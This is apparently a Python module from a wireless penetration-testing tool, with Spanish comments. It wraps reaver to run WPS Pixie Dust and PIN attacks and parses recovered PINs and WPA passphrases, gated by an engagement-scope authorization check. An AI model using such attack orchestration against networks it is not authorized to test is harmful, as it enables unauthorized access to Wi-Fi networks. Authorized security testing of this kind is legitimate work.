"""Wrapper de reaver para ataques WPS (Pixie Dust y PIN).

reaver ataca la implementación de WPS de un AP. En modo *Pixie Dust* (``-K 1``)
explota una debilidad offline en la generación de nonces de algunos chipsets
(rápido); en modo PIN prueba PINs contra el AP. WIRON lo orquesta **solo contra
un BSSID autorizado** dentro del ``scope`` y tras declarar autorización; en caso
contrario se bloquea, igual que el deauth.

El parseo de la salida es puro (``parse_reaver_output``) y por tanto testeable
sin ejecutar reaver.
"""

from __future__ import annotations

import logging
import re
from dataclasses import dataclass

from wiron.authorization import EngagementScope, ensure_target_authorized
from wiron.core.validators import validate_bssid, validate_channel, validate_interface
from wiron.modules.base import ToolWrapper

logger = logging.getLogger(__name__)

_PIN_RE = re.compile(r"WPS PIN:\s*'?([0-9]{4,8})'?", re.IGNORECASE)
_PSK_RE = re.compile(r"WPA PSK:\s*'([^']*)'", re.IGNORECASE)
_SSID_RE = re.compile(r"AP SSID:\s*'([^']*)'", re.IGNORECASE)
_PIN_INPUT_RE = re.compile(r"^[0-9]{4,8}$")


def _validate_pin(pin: str) -> str:
    """Valida un PIN WPS (4–8 dígitos). Defensa en profundidad."""
    if not _PIN_INPUT_RE.match(pin or ""):
        raise ValueError(f"PIN WPS inválido: {pin!r}")
    return pin


@dataclass(slots=True, frozen=True)
class WpsAttackResult:
    """Resultado de un ataque WPS con reaver."""

    bssid: str
    success: bool
    pin: str | None = None
    psk: str | None = None
    ssid: str | None = None
    raw: str = ""


def parse_reaver_output(bssid: str, text: str) -> WpsAttackResult:
    """Parsea la salida de reaver en un :class:`WpsAttackResult` (puro)."""
    pin_m = _PIN_RE.search(text)
    psk_m = _PSK_RE.search(text)
    ssid_m = _SSID_RE.search(text)
    pin = pin_m.group(1) if pin_m else None
    psk = psk_m.group(1) if psk_m else None
    ssid = ssid_m.group(1) if ssid_m else None
    return WpsAttackResult(
        bssid=bssid,
        success=pin is not None or bool(psk),
        pin=pin,
        psk=psk,
        ssid=ssid,
        raw=text,
    )


class Reaver(ToolWrapper):
    """Orquesta reaver para ataques WPS dirigidos y autorizados."""

    binary = "reaver"
    apt_package = "reaver"
    version_flag = "-h"

    @staticmethod
    def build_argv(
        interface: str,
        bssid: str,
        *,
        channel: int | None = None,
        pixie_dust: bool = True,
        pin: str | None = None,
        extra: list[str] | None = None,
    ) -> list[str]:
        """Construye la invocación de reaver (puro, testeable)."""
        argv = [
            "reaver",
            "-i",
            validate_interface(interface),
            "-b",
            validate_bssid(bssid),
            "-vv",
        ]
        if channel is not None:
            argv += ["-c", str(validate_channel(channel))]
        if pixie_dust:
            argv += ["-K", "1"]
        if pin is not None:
            argv += ["-p", _validate_pin(pin)]
        if extra:
            argv += extra
        return argv

    def attack(
        self,
        interface: str,
        bssid: str,
        *,
        scope: EngagementScope,
        channel: int | None = None,
        pixie_dust: bool = True,
        pin: str | None = None,
        timeout: float = 180.0,
    ) -> WpsAttackResult:
        """Ejecuta un ataque WPS. **Requiere autorización y objetivo en scope.**

        Pensado para una red PROPIA/AUTORIZADA. Se bloquea si no se declaró
        autorización o si el objetivo no está en el alcance declarado.
        """
        ensure_target_authorized(scope, bssid=bssid)
        self.require()
        argv = self.build_argv(
            interface, bssid, channel=channel, pixie_dust=pixie_dust, pin=pin
        )
        logger.warning("Ataque WPS AUTORIZADO a %s (pixie_dust=%s)", bssid, pixie_dust)
        res = self._runner.run(argv, timeout=timeout, check=False)
        return parse_reaver_output(validate_bssid(bssid), res.stdout + "\n" + res.stderr)
